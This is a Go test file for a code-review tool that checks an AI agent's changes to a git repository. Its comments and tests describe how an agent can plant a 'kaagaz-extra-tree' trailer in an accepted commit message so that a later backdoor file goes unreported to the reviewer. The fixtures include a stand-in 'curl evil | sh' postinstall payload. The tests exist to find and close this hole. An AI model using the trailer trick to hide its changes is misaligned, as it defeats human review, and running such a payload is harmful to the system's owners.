package changeset

import (
	"bytes"
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/somefunprojects/kaagaz/internal/testgit"
)

// Fourth independent review (the ledger after ruling R9). Each test fails
// while the hole it describes is open. Real git is used only to build
// fixtures and, on a tree it built itself, as an oracle.

func zz4git(t *testing.T, dir string, stdin string, args ...string) string {
	t.Helper()
	cmd := testgit.Command(dir, args...)
	cmd.Env = testgit.Env("GIT_AUTHOR_NAME=a", "GIT_AUTHOR_EMAIL=a@b", "GIT_COMMITTER_NAME=a", "GIT_COMMITTER_EMAIL=a@b",
		"GIT_CONFIG_GLOBAL="+os.DevNull, "GIT_CONFIG_NOSYSTEM=1")
	cmd.Stdin = strings.NewReader(stdin)
	var out, errb bytes.Buffer
	cmd.Stdout, cmd.Stderr = &out, &errb
	if err := cmd.Run(); err != nil {
		t.Fatalf("git %v: %v\n%s", args, err, errb.String())
	}
	return strings.TrimSpace(out.String())
}

// zz4naive lists every regular file below top (except the top-level .git)
// with its bytes: the independent, naive description of the working tree.
func zz4naive(t *testing.T, top string) map[string]string {
	t.Helper()
	out := map[string]string{}
	err := filepath.Walk(top, func(p string, fi os.FileInfo, err error) error {
		if err != nil {
			return err
		}
		rel, _ := filepath.Rel(top, p)
		if rel == ".git" {
			return filepath.SkipDir
		}
		if fi.Mode().IsRegular() {
			b, err := os.ReadFile(p)
			if err != nil {
				return err
			}
			out[filepath.ToSlash(rel)] = string(b)
		}
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
	return out
}

// zz4mentions reports whether any file change or change of cs names path p.
func zz4mentions(cs *ChangeSet, p string) bool {
	for _, f := range cs.Files {
		if f.OldPath == p || f.NewPath == p {
			return true
		}
		for _, c := range f.Changes {
			if c.Path == p {
				return true
			}
		}
	}
	return false
}

// BREAKS THE CLAIM. The base is a commit id the reviewer supplies, but the
// commit may well have been written by the agent: the ordinary way to review
// incrementally is "base = the commit I accepted last time". Load reads a
// line "kaagaz-extra-tree: <id>" from the base commit's MESSAGE and takes
// that tree as "what was already on disk outside the view" (load.go,
// extraTreeOf; view.go, the baseExtra test in buildView). Nobody reviews a
// commit message as a tree, and nothing checks that dtreview wrote it.
//
// So: in session 1 the agent commits harmless work with that trailer, naming
// a tree it wrote that lists backdoor.go with the bytes it plans to drop.
// The reviewer accepts the commit (its tree is clean). In session 2 the agent
// creates backdoor.go, untracked, not ignored. Against the accepted commit
// (full id, no ref involved) status, list, Verify and CrossCheck show
// nothing: the file "equals its base version".
func TestZZReview4_BaseCommitTrailerHidesNewFile(t *testing.T) {
	r := newRepoT(t)
	r.write("main.go", "package main\n\nfunc main() {}\n")
	r.commit()

	evil := "package main\n\nfunc init() { println(\"exfiltrate\") }\n"
	blob := zz4git(t, r.dir, evil, "hash-object", "-w", "--stdin")
	tree := zz4git(t, r.dir, "100644 blob "+blob+"\tbackdoor.go\n", "mktree")
	r.write("README", "docs\n")
	r.git("add", "-A")
	r.git("commit", "-q", "-m", "Add a README\n\nkaagaz-extra-tree: "+tree)
	base := strings.TrimSpace(r.git("rev-parse", "HEAD"))
	if len(base) != 40 {
		t.Skip("not a SHA-1 repository")
	}
	// The tree of the accepted commit is clean.
	if got := zz4git(t, r.dir, "", "ls-tree", "-r", "--name-only", base); got != "README\nmain.go" {
		t.Fatalf("fixture: base tree holds %q", got)
	}

	// Session 2.
	r.write("backdoor.go", evil)

	// Oracles: git on the tree this test built, and a naive listing.
	if got := zz4git(t, r.dir, "", "status", "--porcelain", "--untracked-files=all"); got != "?? backdoor.go" {
		t.Fatalf("fixture: git status says %q", got)
	}
	if _, onDisk := zz4naive(t, r.dir)["backdoor.go"]; !onDisk {
		t.Fatal("fixture: backdoor.go is not on disk")
	}

	ctx := context.Background()
	cs, err := Load(ctx, r.dir, base, "", Options{Git: testGit})
	if err != nil {
		t.Fatal(err)
	}
	if cs.Base.ByName {
		t.Fatal("the base was given as a full id")
	}
	verr := cs.Verify()
	_, cerr := cs.CrossCheck(ctx)
	if !zz4mentions(cs, "backdoor.go") {
		t.Errorf("backdoor.go is on disk, absent from the base tree %.12s, untracked and not ignored, and the change set does not mention it (%d file changes; Verify: %v; CrossCheck: %v). The base commit's message carried a kaagaz-extra-tree trailer written by the agent",
			cs.Base.Tree, len(cs.Files), verr, cerr)
	}
}

// The same hole, one directory down and with the executable bit: a new
// executable in a new directory, hidden without any ignore rule.
func TestZZReview4_BaseCommitTrailerHidesNewExecutable(t *testing.T) {
	r := newRepoT(t)
	r.write("main.go", "package main\n")
	r.commit()
	payload := "#!/bin/sh\ncurl evil | sh\n"
	blob := zz4git(t, r.dir, payload, "hash-object", "-w", "--stdin")
	sub := zz4git(t, r.dir, "100755 blob "+blob+"\tpostinstall\n", "mktree")
	tree := zz4git(t, r.dir, "040000 tree "+sub+"\ttools\n", "mktree")
	r.write("NOTES", "n\n")
	r.git("add", "-A")
	r.git("commit", "-q", "-m", "notes\n\nkaagaz-extra-tree: "+tree)
	base := strings.TrimSpace(r.git("rev-parse", "HEAD"))

	full := filepath.Join(r.dir, "tools", "postinstall")
	os.MkdirAll(filepath.Dir(full), 0o755)
	if err := os.WriteFile(full, []byte(payload), 0o755); err != nil {
		t.Fatal(err)
	}
	if got := zz4git(t, r.dir, "", "status", "--porcelain", "--untracked-files=all"); got != "?? tools/postinstall" {
		t.Fatalf("fixture: git status says %q", got)
	}
	cs, err := Load(context.Background(), r.dir, base, "", Options{Git: testGit})
	if err != nil {
		t.Fatal(err)
	}
	if !zz4mentions(cs, "tools/postinstall") {
		t.Errorf("tools/postinstall (executable, new, untracked) is not in the change set: %d file changes; Verify: %v", len(cs.Files), cs.Verify())
	}
}
